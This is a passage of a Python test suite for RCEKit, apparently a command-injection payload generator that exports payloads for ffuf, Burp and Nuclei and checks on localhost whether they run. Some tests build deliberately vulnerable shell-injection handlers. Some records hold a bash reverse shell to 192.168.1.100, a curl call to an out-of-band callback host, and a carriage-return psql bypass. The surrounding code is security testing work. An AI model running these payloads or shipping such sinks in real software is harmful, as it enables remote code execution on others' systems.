            self.assertTrue((outdir / "payloads-all.txt").exists())
            self.assertFalse((outdir / "request.txt").exists())
            self.assertFalse((outdir / "run.sh").exists())

    def test_ffuf_export_clears_stale_request_artifacts(self):
        # A profile-backed run followed by a wordlist-only run on the same output
        # directory must not leave the old request.txt/run.sh behind, or an
        # operator could fire a stale runner at the previous target.
        abs_request = {"url": "https://target.example/api/v1/lookup", "method": "POST",
                       "headers": {"Content-Type": "application/json"},
                       "body": '{"host": "FUZZ"}'}
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "run.txt"
            outdir = Path(tmp) / "run_ffuf"
            # First run: concrete host -> request.txt + run.sh created.
            self.gen.save_payloads_to_file(
                file_path=str(out), output_format="ffuf", request_template=abs_request,
                selected_categories=["basic_enum"], selected_environments=["unix"],
                selected_contexts=["json"], selected_encodings=["none"],
            )
            self.assertTrue((outdir / "request.txt").exists())
            self.assertTrue((outdir / "run.sh").exists())
            # Second run on the same dir with no profile -> stale runner is gone.
            self.gen.save_payloads_to_file(
                file_path=str(out), output_format="ffuf",
                selected_categories=["basic_enum"], selected_environments=["unix"],
                selected_contexts=["raw"], selected_encodings=["none"],
            )
            self.assertTrue((outdir / "payloads-all.txt").exists())
            self.assertFalse((outdir / "request.txt").exists())
            self.assertFalse((outdir / "run.sh").exists())

    def test_export_is_profile_request_aware(self):
        request = {"url": "/api/v1/lookup", "method": "POST",
                   "headers": {"Content-Type": "application/json"},
                   "body": '{"host": "FUZZ"}'}
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "run.txt"
            # Burp request.txt reflects the profile's method/path/body.
            self.gen.save_payloads_to_file(
                file_path=str(out), output_format="burp", request_template=request,
                selected_categories=["basic_enum"], selected_environments=["unix"],
                selected_contexts=["raw"], selected_encodings=["none"],
            )
            burp_req = (Path(tmp) / "run_burp" / "request.txt").read_text(encoding="utf-8")
            self.assertIn("POST /api/v1/lookup HTTP/1.1", burp_req)
            self.assertIn("Content-Type: application/json", burp_req)
            self.assertIn('{"host": "\xa7payload\xa7"}', burp_req)

            # Nuclei templates embed the same request with the payload marker.
            out2 = Path(tmp) / "run2.txt"
            self.gen.save_payloads_to_file(
                file_path=str(out2), output_format="nuclei", request_template=request,
                selected_environments=["unix"], mode="detection",
                max_safety="stateful", include_blocking=True,
            )
            templates = "\n".join(t.read_text(encoding="utf-8") for t in (Path(tmp) / "run2_nuclei").glob("*.yaml"))
            self.assertIn("POST /api/v1/lookup HTTP/1.1", templates)
            self.assertIn('{"host": "{{payload}}"}', templates)

    def test_nuclei_export_writes_valid_templates(self):
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "run.txt"
            count = self.gen.save_payloads_to_file(
                file_path=str(out), output_format="nuclei",
                selected_environments=["unix"], mode="detection",
                oob_domain="x.oast.pro", max_safety="stateful", include_blocking=True,
            )
            self.assertGreater(count, 0)
            outdir = Path(tmp) / "run_nuclei"
            templates = list(outdir.glob("*.yaml"))
            self.assertTrue(templates)
            joined = "\n".join(t.read_text(encoding="utf-8") for t in templates)
            # OOB templates must use the interactsh placeholder, not a real host.
            self.assertIn("{{interactsh-url}}", joined)
            self.assertIn("interactsh_protocol", joined)
            # Time templates normalise sleeps and never include hanging tails.
            time_files = list(outdir.glob("*-time.yaml"))
            if time_files:
                time_text = "\n".join(t.read_text(encoding="utf-8") for t in time_files)
                self.assertIn("duration>=6", time_text)
                self.assertNotIn("tail -f", time_text)


    def test_verify_confirms_execution_against_local_target(self):
        import http.server
        import os
        import socketserver
        import threading
        import urllib.parse as up

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                q = up.parse_qs(up.urlparse(self.path).query)
                host = q.get("host", [""])[0]
                pipe = sh_popen("echo " + host + " 2>&1")  # command injection sink
                out = pipe.read()
                pipe.close()
                self.send_response(200)
                self.end_headers()
                try:
                    self.wfile.write(out.encode(errors="replace"))
                except BrokenPipeError:
                    pass

        server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        try:
            records = self.gen.generate_payload_records(
                selected_categories=["basic_enum"], selected_environments=["unix"],
                selected_contexts=["raw"], selected_encodings=["none"],
            )
            results = self.gen.run_verification(
                records, url=f"http://127.0.0.1:{port}/lookup?host=FUZZ",
            )
            confirmed = [r for r in results if r["verdict"] == "executed"]
            self.assertTrue(confirmed, "the harness must confirm at least one RCE")
            self.assertTrue(any(r["payload"] == "; id" for r in confirmed))
        finally:
            server.shutdown()
            server.server_close()

    def test_timing_oracle_requires_a_reproducible_delay(self):
        # A blocking/timing payload is only "executed" when the delay clears the
        # noise margin AND reproduces on the re-fire; a one-off spike is jitter.
        rec = make_record(payload="; sleep 8", expected_channel="timing", blocking=True)
        confirmed, _ = self.gen._evaluate_verify(
            rec, 200, "", elapsed=8.4, baseline=1.0, margin=2.0, elapsed_confirm=8.1)
        self.assertEqual(confirmed, "executed")
        # First request was slow but the delay did not reproduce -> not execution.
        jitter, _ = self.gen._evaluate_verify(
            rec, 200, "", elapsed=8.4, baseline=1.0, margin=2.0, elapsed_confirm=1.2)
        self.assertEqual(jitter, "no-delay")
        # Below the margin at all -> not a delay.
        quick, _ = self.gen._evaluate_verify(
            rec, 200, "", elapsed=1.5, baseline=1.0, margin=2.0, elapsed_confirm=None)
        self.assertEqual(quick, "no-delay")

    def test_reflection_oracle_rejects_signature_present_without_payload(self):
        # The command-output signature confirms execution only when it is absent
        # from the payload-free control response.
        rec = make_record(payload="; id", match=r"uid=\d+", expected_channel="response")
        confirmed, _ = self.gen._evaluate_verify(
            rec, 200, "uid=0(root) gid=0(root)", elapsed=0.1, baseline=0.1,
            control_body="welcome home")
        self.assertEqual(confirmed, "executed")
        # Same signature already in the baseline response -> not proof of execution.
        inconclusive, _ = self.gen._evaluate_verify(
            rec, 200, "uid=0(root) gid=0(root)", elapsed=0.1, baseline=0.1,
            control_body="debug: uid=0(root) always shown")
        self.assertEqual(inconclusive, "inconclusive")

    def test_verify_marks_always_reflected_signature_inconclusive(self):
        # End-to-end: a target that echoes the signature regardless of input must
        # not be reported as a confirmed RCE.
        import http.server
        import socketserver
        import threading

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                self.send_response(200)
                self.end_headers()
                # Signature present for every request, payload or not.
                self.wfile.write(b"uid=0(root) gid=0(root) groups=0(root)")

        server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        try:
            records = self.gen.generate_payload_records(
                selected_categories=["basic_enum"], selected_environments=["unix"],
                selected_contexts=["raw"], selected_encodings=["none"],
            )
            results = self.gen.run_verification(
                records, url=f"http://127.0.0.1:{port}/lookup?host=FUZZ",
            )
            id_results = [r for r in results if r["payload"] == "; id"]
            self.assertTrue(id_results)
            self.assertEqual(id_results[0]["verdict"], "inconclusive")
            self.assertFalse(any(r["verdict"] == "executed" for r in results),
                             "a signature echoed regardless of payload must not confirm")
        finally:
            server.shutdown()
            server.server_close()

    def test_encode_for_location(self):
        # Each injection point gets its own on-the-wire encoding.
        self.assertEqual(self.gen._encode_for_location("; id", "query_value"), "%3B%20id")
        self.assertEqual(self.gen._encode_for_location("; id", "url_path"), "%3B%20id")
        self.assertEqual(self.gen._encode_for_location("; id", "form_value"), "%3B+id")
        # A JSON string body is escaped only — never percent-encoded.
        self.assertEqual(self.gen._encode_for_location("; id", "json_string"), "; id")
        self.assertEqual(self.gen._encode_for_location('a"b\\c', "json_string"), 'a\\"b\\\\c')
        # Headers stay on one line.
        self.assertEqual(self.gen._encode_for_location("a\r\nb", "header"), "a  b")
        self.assertEqual(self.gen._encode_for_location("; id", "raw"), "; id")
        with self.assertRaises(ValueError):
            self.gen._encode_for_location("x", "bogus")

    def test_detect_body_location(self):
        # Body shape drives the default...
        self.assertEqual(self.gen._detect_body_location('{"host": "FUZZ"}', []), "json_string")
        self.assertEqual(self.gen._detect_body_location('host=FUZZ&x=1', []), "form_value")
        self.assertEqual(self.gen._detect_body_location('FUZZ', []), "raw")
        # ...and an explicit Content-Type wins over the shape.
        self.assertEqual(
            self.gen._detect_body_location('FUZZ', ["Content-Type: application/json"]), "json_string")
        self.assertEqual(
            self.gen._detect_body_location('FUZZ', ["Content-Type: application/x-www-form-urlencoded"]),
            "form_value")

    def test_build_verify_request_encodes_per_injection_point(self):
        # The URL marker is percent-encoded (server URL-decodes it back)...
        target, body, hdrs = self.gen._build_verify_request(
            "; id", url="http://t/?x=FUZZ", data=None, headers=None,
            url_location="query_value", body_location="raw")
        self.assertEqual(target, "http://t/?x=%3B%20id")
        # ...while a JSON body is escaped, NOT percent-encoded: the old blanket
        # URL-encoding handed the sink a literal "%3B%20id" and broke every JSON
        # injection. Regression guard for that bug.
        _, body, _ = self.gen._build_verify_request(
            "; id", url="http://t/api", data='{"host": "FUZZ"}', headers=None,
            url_location="query_value", body_location="json_string")
        self.assertEqual(body, b'{"host": "; id"}')
        self.assertNotIn(b"%3B", body)
        # Headers carry the payload verbatim on a single line.
        _, _, hdrs = self.gen._build_verify_request(
            "; id", url="http://t/", data=None, headers=["X-Fuzz: FUZZ"],
            url_location="query_value", body_location="raw")
        self.assertEqual(hdrs["X-Fuzz"], "; id")

    def test_verify_confirms_execution_in_json_body(self):
        # End-to-end regression: a JSON-body command-injection sink must be
        # confirmed. With the old blanket URL-encoding the sink received
        # "%3B%20id" and nothing ever executed.
        import http.server
        import json as _json
        import os
        import socketserver
        import threading

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_POST(self):
                length = int(self.headers.get("Content-Length", 0))
                raw = self.rfile.read(length).decode(errors="replace")
                try:
                    host = _json.loads(raw).get("host", "")
                except Exception:
                    host = ""
                pipe = sh_popen("echo " + host + " 2>&1")  # command injection sink
                out = pipe.read()
                pipe.close()
                self.send_response(200)
                self.end_headers()
                try:
                    self.wfile.write(out.encode(errors="replace"))
                except BrokenPipeError:
                    pass

        server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        try:
            records = self.gen.generate_payload_records(
                selected_categories=["basic_enum"], selected_environments=["unix"],
                selected_contexts=["raw"], selected_encodings=["none"],
            )
            results = self.gen.run_verification(
                records, url=f"http://127.0.0.1:{port}/api", method="POST",
                data='{"host": "FUZZ"}',
                headers=["Content-Type: application/json"],
            )
            confirmed = [r for r in results if r["verdict"] == "executed"]
            self.assertTrue(confirmed, "a JSON-body RCE must be confirmed")
            self.assertTrue(any(r["payload"] == "; id" for r in confirmed))
        finally:
            server.shutdown()
            server.server_close()

    def test_canary_oracle_rejects_reflected_token(self):
        # The same-token control disambiguates reflection from execution.
        rec = make_record(payload="echo DETECTION_ABC123", token="ABC123",
                          match=r"ABC123", expected_channel="response")
        # Token in the response AND in the inert same-token control -> the target
        # echoes input, so the match is not proof of execution.
        reflected, _ = self.gen._evaluate_verify(
            rec, 200, "you sent: echo DETECTION_ABC123", elapsed=0.1, baseline=0.1,
            control_body="you sent: rcekit-control-ABC123")
        self.assertEqual(reflected, "inconclusive")
        # Token in the response but absent from the inert control -> execution.
        executed, _ = self.gen._evaluate_verify(
            rec, 200, "DETECTION_ABC123", elapsed=0.1, baseline=0.1,
            control_body="(command not found)")
        self.assertEqual(executed, "executed")

    def _run_detection_echo_verify(self, handler_cls):
        import socketserver
        import threading

        server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), handler_cls)
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        try:
            records = [
                r for r in self.gen.generate_payload_records(
                    mode="detection", selected_environments=["unix"],
                    selected_contexts=["raw"], selected_encodings=["none"])
                if r.payload.startswith("echo DETECTION_")
            ]
            self.assertTrue(records, "expected a canary detection payload")
            results = self.gen.run_verification(
                records, url=f"http://127.0.0.1:{port}/lookup?host=FUZZ")
            return [r for r in results if r["payload"].startswith("echo DETECTION_")]
        finally:
            server.shutdown()
            server.server_close()

    def test_verify_canary_inconclusive_against_reflecting_target(self):
        # A target that echoes input back returns the canary without executing
        # anything, so it must never be reported as confirmed execution.
        import http.server
        import urllib.parse as up

        class Reflect(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                q = up.parse_qs(up.urlparse(self.path).query)
                host = q.get("host", [""])[0]
                self.send_response(200)
                self.end_headers()
                self.wfile.write(host.encode(errors="replace"))  # reflect, do NOT execute

        echoed = self._run_detection_echo_verify(Reflect)
        self.assertTrue(echoed)
        self.assertEqual(echoed[0]["verdict"], "inconclusive")
        self.assertFalse(any(r["verdict"] == "executed" for r in echoed),
                         "a reflected canary must not confirm execution")

    def test_verify_canary_confirmed_against_executing_target(self):
        # A target that actually runs the input yields the canary only for the
        # executing payload, not for the inert same-token control -> confirmed.
        import http.server
        import os
        import urllib.parse as up

        class Execute(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                q = up.parse_qs(up.urlparse(self.path).query)
                host = q.get("host", [""])[0]
                pipe = sh_popen(host + " 2>/dev/null")  # runs the input directly
                out = pipe.read()
                pipe.close()
                self.send_response(200)
                self.end_headers()
                try:
                    self.wfile.write(out.encode(errors="replace"))
                except BrokenPipeError:
                    pass

        executed = self._run_detection_echo_verify(Execute)
        self.assertTrue(executed)
        self.assertEqual(executed[0]["verdict"], "executed")

    def test_expected_delay_ms_is_runtime_aware(self):
        cases = [
            ("sleep 5", "unix", 5000),
            ("sleep 2", "docker", 2000),
            ("sleep 1", "ruby", 1000),
            ("timeout /T 5", "windows", 5000),
            ("Start-Sleep -Seconds 3", "powershell", 3000),
            ("Start-Sleep -Milliseconds 500", "powershell", 500),
            ("import time; time.sleep(2)", "python", 2000),
            ("__import__('time').sleep(1)", "python", 1000),
            ("Thread.sleep(2000)", "java", 2000),
            ("System.Threading.Thread.Sleep(2000)", "dotnet", 2000),
            ("select(undef, undef, undef, 1)", "perl", 1000),
            ("time.Sleep(1 * time.Second)", "go", 1000),
            ("SELECT pg_sleep(1)", "sql", 1000),
            ("setTimeout(()=>console.log('x'), 1000)", "nodejs", 1000),
            ("echo DETECTION_ABC", "unix", None),  # not a sleep
        ]
        for payload, env, expected in cases:
            self.assertEqual(self.gen._expected_delay_ms(payload, env), expected,
                             f"{payload!r} @ {env}")

    def test_generated_blocking_record_carries_expected_delay(self):
        records = list(self.gen.generate_payload_records(
            mode="detection", selected_environments=["unix"],
            selected_contexts=["raw"], selected_encodings=["none"],
            include_blocking=True))
        sleeps = [r for r in records if r.payload == "sleep 5"]
        self.assertTrue(sleeps, "the blocking 'sleep 5' detection payload should be present")
        self.assertTrue(sleeps[0].blocking)
        self.assertEqual(sleeps[0].expected_delay_ms, 5000)
        # A non-blocking payload leaves the field unset.
        echoes = [r for r in records if r.payload.startswith("echo DETECTION_")]
        self.assertTrue(echoes)
        self.assertIsNone(echoes[0].expected_delay_ms)

    def test_oob_pending_survives_a_timed_out_delivery(self):
        # An OOB payload is confirmed out-of-band, so a timed-out delivery
        # request (status=None) must stay oob-pending, not become a flat error.
        rec = make_record(payload="; curl http://x/", expected_channel="interactsh", token="TOK")
        verdict, _ = self.gen._evaluate_verify(
            rec, None, "timed out", elapsed=8.0, baseline=1.0, margin=2.0)
        self.assertEqual(verdict, "oob-pending")

    def test_timing_timeout_is_a_candidate_not_an_error(self):
        rec = make_record(payload="; sleep 8", expected_channel="timing", blocking=True)
        # Hung past the timeout for at least the margin -> the hang may be the
        # sleep itself, so surface it as a candidate rather than a flat error.
        verdict, _ = self.gen._evaluate_verify(
            rec, None, "timed out", elapsed=6.0, baseline=1.0, margin=2.0)
        self.assertEqual(verdict, "timing-candidate-on-timeout")
        # A short hang that never cleared the margin is just an error.
        verdict, _ = self.gen._evaluate_verify(
            rec, None, "boom", elapsed=1.2, baseline=1.0, margin=2.0)
        self.assertEqual(verdict, "error")

    def test_verify_confirms_subsecond_sleep_via_expected_delay(self):
        # A 1s sleep — impossible to confirm under the old flat 2s floor — is
        # confirmed once the threshold adapts to the payload's expected delay.
        import http.server
        import socketserver
        import threading
        import time as _time
        import urllib.parse as up

        class Sleeper(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                q = up.parse_qs(up.urlparse(self.path).query)
                host = q.get("host", [""])[0]
                if "sleep" in host:
                    _time.sleep(1.0)  # the injected 1s sleep executes here
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"")

        server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Sleeper)
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        try:
            records = [make_record(payload="; sleep 1", expected_channel="timing",
                                   blocking=True, expected_delay_ms=1000)]
            results = self.gen.run_verification(
                records, url=f"http://127.0.0.1:{port}/lookup?host=FUZZ")
            self.assertEqual(results[0]["verdict"], "executed")
        finally:
            server.shutdown()
            server.server_close()

    def test_build_verification_plan(self):
        recs = [
            make_record(payload="; id", category="basic_enum", safety="safe"),
            make_record(payload="; id", category="basic_enum", safety="safe"),  # duplicate
            make_record(payload="bash -i >& /dev/tcp/192.168.1.100/4444 0>&1",
                        category="reverse_shells", safety="intrusive"),
            make_record(payload="; curl http://tok.oob.example/", category="oob",
                        safety="intrusive", expected_channel="interactsh",
                        token="tok", oob_host="tok.oob.example"),
        ]
        lines, to_send = rcekit.build_verification_plan(
            recs, "GET", "http://t/?x=FUZZ",
            attacker_ip="192.168.1.100", attacker_domain="attacker.com")
        self.assertEqual(len(to_send), 3, "duplicate payloads collapse")
        text = "\n".join(lines)
        self.assertIn("3 unique payloads", text)
        self.assertIn("HIGH-IMPACT", text)
        self.assertIn("reverse_shells", text)
        self.assertIn("192.168.1.100", text)          # reverse-shell callback host
        self.assertIn("oob.example", text)            # OOB callback domain
        # --max-payloads caps what will be sent.
        _, capped = rcekit.build_verification_plan(recs, "GET", "u", max_payloads=1)
        self.assertEqual(len(capped), 1)


    def test_interleave_round_robins_buckets(self):
        recs = ([make_record(payload=f"u{i}", environment="unix") for i in range(3)]
                + [make_record(payload=f"w{i}", environment="windows") for i in range(2)])
        out = list(RCEKit._interleave(recs, key=lambda r: r.environment))
        self.assertEqual(len(out), 5)
        # The first two span both buckets instead of exhausting 'unix' first.
        self.assertEqual(out[0].environment, "unix")
        self.assertEqual(out[1].environment, "windows")

    def test_shared_payload_keeps_per_environment_provenance(self):
        records = list(self.gen.generate_payload_records(
            selected_categories=["basic_enum"], selected_environments=["unix", "windows"],
            selected_contexts=["raw"], selected_encodings=["none"]))
        whoami_envs = {r.environment for r in records if r.payload == "whoami"}
        # A command shared across environments keeps a record for each, not just
        # whichever emitted it first.
        self.assertIn("unix", whoami_envs)
        self.assertIn("windows", whoami_envs)

    def test_max_payloads_samples_across_buckets(self):
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "c.jsonl"
            self.gen.save_payloads_to_file(
                file_path=str(out), max_payloads=30, output_format="jsonl",
                selected_encodings=["none"])
            rows = [json.loads(line) for line in out.read_text(encoding="utf-8").splitlines() if line.strip()]
            self.assertLessEqual(len(rows), 30)
            self.assertGreater(len({r["category"] for r in rows}), 1,
                               "a capped run must span more than one category")
            self.assertGreater(len({r["environment"] for r in rows}), 1,
                               "a capped run must span more than one environment")

    def test_text_output_has_no_duplicate_lines(self):
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "c.txt"
            self.gen.save_payloads_to_file(
                file_path=str(out), output_format="text",
                selected_categories=["basic_enum"],
                selected_environments=["unix", "windows"],
                selected_contexts=["raw"], selected_encodings=["none"])
            lines = [line for line in out.read_text(encoding="utf-8").splitlines() if line.strip()]
            self.assertTrue(lines)
            self.assertEqual(len(lines), len(set(lines)),
                             "the text wordlist must not repeat payload lines")


class VerifySafeByDefaultTestCase(unittest.TestCase):
    """The CLI must not fire high-impact payloads at a target by default."""

    def _serve(self):
        import http.server
        import socketserver
        import threading

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def _ok(self):
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"ok")

            do_GET = _ok
            do_POST = _ok

        server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        return server, port

    def _run(self, *args):
        return subprocess.run(
            [sys.executable, str(SCRIPT), *args],
            cwd=str(REPO_ROOT), capture_output=True, text=True, timeout=120,
        )

    def test_reverse_shells_are_held_back_by_default(self):
        server, port = self._serve()
        try:
            url = f"http://127.0.0.1:{port}/?x=FUZZ"
            # Default: reverse shells are 'intrusive', so nothing is fired.
            safe = self._run("--acknowledge-consent", "--categories", "reverse_shells",
                             "--environments", "unix", "--verify-url", url)
            self.assertEqual(safe.returncode, 0, safe.stderr)
            self.assertIn("0 unique payloads to send", safe.stdout)
            self.assertIn("--verify-active-risk intrusive", safe.stdout)
            # Opt in: now they are included and the plan flags the high-impact set.
            active = self._run("--acknowledge-consent", "--categories", "reverse_shells",
                               "--environments", "unix", "--verify-active-risk", "intrusive",
                               "--max-payloads", "15", "--verify-url", url)
            self.assertEqual(active.returncode, 0, active.stderr)
            self.assertIn("HIGH-IMPACT", active.stdout)
            self.assertIn("reverse_shells", active.stdout)
            self.assertIn("192.168.1.100", active.stdout)  # reverse-shell callback host
            self.assertNotIn("0 unique payloads to send", active.stdout)
        finally:
            server.shutdown()
            server.server_close()


class DoctorTestCase(unittest.TestCase):
    """Corpus integrity check and hard-fail on a missing/empty corpus."""

    def _run(self, *args):
        return subprocess.run(
            [sys.executable, str(SCRIPT), *args],
            cwd=str(REPO_ROOT), capture_output=True, text=True, timeout=120,
        )

    def test_check_integrity_ok_on_shipped_corpus(self):
        ok, report = RCEKit().check_integrity()
        self.assertTrue(ok)
        self.assertTrue(any("corpus loaded and parsed" in line for line in report))

    def test_check_integrity_fails_on_missing_corpus(self):
        gen = RCEKit(template_path=Path("/no/such/corpus.json"))
        ok, report = gen.check_integrity()
        self.assertFalse(ok)
        self.assertTrue(any("FAIL" in line for line in report))
        self.assertFalse(gen.corpus_ready("exploit")[0])
        self.assertFalse(gen.corpus_ready("detection")[0])

    def test_corpus_ready_is_mode_aware(self):
        with tempfile.TemporaryDirectory() as tmp:
            tf = Path(tmp) / "only_detection.json"
            tf.write_text(json.dumps(
                {"detection_payloads": {"unix": ["echo DETECTION_{canary}"]}}))
            gen = RCEKit(template_path=tf)
            self.assertTrue(gen.corpus_ready("detection")[0])
            self.assertFalse(gen.corpus_ready("exploit")[0])  # no exploit categories

    def test_doctor_cli_exit_codes(self):
        good = self._run("--doctor")
        self.assertEqual(good.returncode, 0)
        self.assertIn("[doctor] OK", good.stdout)
        bad = self._run("--doctor", "--template-file", "/no/such/corpus.json")
        self.assertEqual(bad.returncode, 1)
        self.assertIn("PROBLEMS FOUND", bad.stdout)

    def test_run_hard_fails_on_missing_corpus(self):
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "d.txt"
            res = self._run("--detection-only", "--template-file", "/no/such/corpus.json",
                            "-o", str(out))
            self.assertEqual(res.returncode, 1)
            self.assertIn("Refusing to run", res.stdout)
            self.assertFalse(out.exists())


class InstalledShapeTestCase(unittest.TestCase):
    """How RCEKit behaves with no corpus directory beside it.

    That is what an installed wheel looks like — `py-modules = ["rcekit"]` ships
    the module and nothing else — and what a lone `rcekit.py` curled onto a jump
    box looks like. In both, the embedded corpus *is* the corpus: nothing is
    missing, so nothing should be reported as missing.

    The distinction that carries this is the corpus **directory**, not the file.
    A `templates/` directory that exists without its `payloads.json` is a
    checkout where something was deleted or never generated, and staying quiet
    about that would let someone believe they were running an edited corpus when
    they were not."""

    def _copy_module(self, directory):
        target = Path(directory) / "rcekit.py"
        target.write_bytes(SCRIPT.read_bytes())
        return target

    def _run(self, cwd, *args):
        return subprocess.run(
            [sys.executable, "rcekit.py", *args],
            cwd=str(cwd), capture_output=True, text=True, timeout=120,
        )

    def test_no_corpus_directory_is_silent_and_healthy(self):
        with tempfile.TemporaryDirectory() as tmp:
            self._copy_module(tmp)
            res = self._run(tmp, "--doctor")
        self.assertEqual(res.returncode, 0, res.stdout + res.stderr)
        self.assertIn("[doctor] OK", res.stdout)
        # The two things that made an installed run read as broken.
        self.assertNotIn("not found", res.stdout)
        self.assertNotIn("[i] Using the built-in payload corpus", res.stdout)

    def test_the_doctor_names_the_embedded_corpus_as_a_source_not_a_fault(self):
        with tempfile.TemporaryDirectory() as tmp:
            self._copy_module(tmp)
            res = self._run(tmp, "--doctor")
        self.assertIn("corpus: built-in (embedded in rcekit.py)", res.stdout)
        self.assertIn("[ok] corpus loaded and parsed", res.stdout)

    def test_a_corpus_directory_without_its_file_still_says_so(self):
        with tempfile.TemporaryDirectory() as tmp:
            self._copy_module(tmp)
            (Path(tmp) / "templates").mkdir()
            res = self._run(tmp, "--doctor")
        self.assertEqual(res.returncode, 0, res.stdout + res.stderr)
        self.assertIn("[i] Using the built-in payload corpus", res.stdout)

    def test_a_corrupt_corpus_beside_the_module_still_refuses_to_run(self):
        # The fallback is for an *absent* corpus only. Falling back over a
        # corrupt one would mask a truncated or tampered file, which is the case
        # the hard-fail was written for.
        with tempfile.TemporaryDirectory() as tmp:
            self._copy_module(tmp)
            templates = Path(tmp) / "templates"
            templates.mkdir()
            (templates / "payloads.json").write_text("{ not json", encoding="utf-8")
            doctor = self._run(tmp, "--doctor")
            run = self._run(tmp, "--detection-only", "-o", str(Path(tmp) / "out.txt"))
        self.assertEqual(doctor.returncode, 1, doctor.stdout)
        self.assertIn("[FAIL]", doctor.stdout)
        self.assertEqual(run.returncode, 1, run.stdout)

    def test_an_explicit_template_file_never_falls_back(self):
        # "I pointed at my corpus" has to keep meaning what it says, whatever
        # layout the module is running from.
        with tempfile.TemporaryDirectory() as tmp:
            self._copy_module(tmp)
            out = Path(tmp) / "out.txt"
            res = self._run(tmp, "--detection-only", "--template-file",
                            str(Path(tmp) / "nope.json"), "-o", str(out))
            self.assertEqual(res.returncode, 1, res.stdout)
            self.assertFalse(out.exists(), "a refused run must not leave output behind")

    def test_a_detection_run_works_with_no_corpus_directory(self):
        # The embedded corpus has to actually serve a run, not merely pass the
        # doctor: an installed wheel has nothing else to fall back to.
        with tempfile.TemporaryDirectory() as tmp:
            self._copy_module(tmp)
            out = Path(tmp) / "payloads.txt"
            res = self._run(tmp, "--detection-only", "-o", str(out), "--max-payloads", "5")
            self.assertEqual(res.returncode, 0, res.stdout + res.stderr)
            self.assertTrue(out.exists())
            self.assertTrue(out.read_text(encoding="utf-8").strip())


class NewSinkCoverageTestCase(unittest.TestCase):
    """Sinks added from the real-world Vulhub evaluation. Each new payload must
    carry the right machine-readable oracle so verification can confirm it."""

    def setUp(self):
        self.gen = RCEKit()

    def test_exec_ast_python_sink_confirms_via_command_oracle(self):
        # Langflow-class sink: exec() of AST function-defs runs decorators and
        # default-arg expressions. Payloads are function definitions; the existing
        # command oracles must still attach.
        records = list(self.gen.generate_payload_records(
            selected_categories=["code_execution"], selected_environments=["python"],
            selected_contexts=["raw"], selected_encodings=["none"],
        ))
        exec_ast = [r for r in records if r.sink == "exec_ast"]
        self.assertTrue(exec_ast, "exec_ast sink must emit payloads")
        self.assertTrue(all(("def " in r.payload or "@" in r.payload) for r in exec_ast))
        self.assertTrue(any(r.match == r"uid=\d+" for r in exec_ast))
        self.assertTrue(any(r.match and "root:" in r.match for r in exec_ast))

    def test_expression_template_nodejs_sink_present_with_oracle(self):
        # n8n-class sink: server-side {{ }} expression evaluation with a sandbox
        # escape reaching child_process.
        records = list(self.gen.generate_payload_records(
            selected_categories=["code_execution"], selected_environments=["nodejs"],
            selected_contexts=["raw"], selected_encodings=["none"],
        ))
        expr = [r for r in records if r.sink == "expression_template"]
        self.assertTrue(expr, "expression_template sink must emit payloads")
        self.assertTrue(any("this.process" in r.payload for r in expr))
        self.assertTrue(any(r.match == r"uid=\d+" for r in expr))

    def test_psql_meta_command_sink_carries_cr_bypass_and_oracle(self):
        # pgAdmin-class sink: psql \! meta-command with a CR (\r) validator bypass.
        records = list(self.gen.generate_payload_records(
            selected_categories=["code_execution"], selected_environments=["postgres"],
            selected_contexts=["raw"], selected_encodings=["none"],
        ))
        psql = [r for r in records if r.sink == "psql_meta_command"]
        self.assertTrue(psql, "psql_meta_command sink must emit payloads")
        self.assertTrue(any("\r" in r.payload and "\\!" in r.payload for r in psql),
                        "a CR-separated \\! bypass variant must be present")
        self.assertTrue(any(r.match == r"uid=\d+" for r in psql))

    def test_math_canary_is_a_unique_product_not_49(self):
        # The fixed 7*7=49 signature collides with any '49' on the page; the {math}
        # canary must expand to a random product with a matching unique oracle.
        seen_products = set()
        for _ in range(5):
            gen = RCEKit()
            records = list(gen.generate_payload_records(
                selected_categories=["code_execution"], selected_environments=["python"],
                selected_contexts=["raw"], selected_encodings=["none"],
            ))
            # The canary is a multi-digit product ({{ 1234*5678 }}); match it
            # precisely so it is never confused with the fixed {{7*7}} probe.
            math = [r for r in records
                    if re.fullmatch(r"\{\{\s*\d{3,}\*\d{3,}\s*\}\}", r.payload.strip())]
            self.assertTrue(math, "a {math} canary payload must be emitted")
            for r in math:
                m = re.search(r"(\d+)\*(\d+)", r.payload)
                product = int(m.group(1)) * int(m.group(2))
                self.assertRegex(str(product), r.match)
                self.assertNotEqual(product, 49)
                seen_products.add(product)
        self.assertGreater(len(seen_products), 1, "products must be randomized per run")


class EncodedOracleTestCase(unittest.TestCase):
    """O5: the confirmation oracle must see through common output wrappers so a
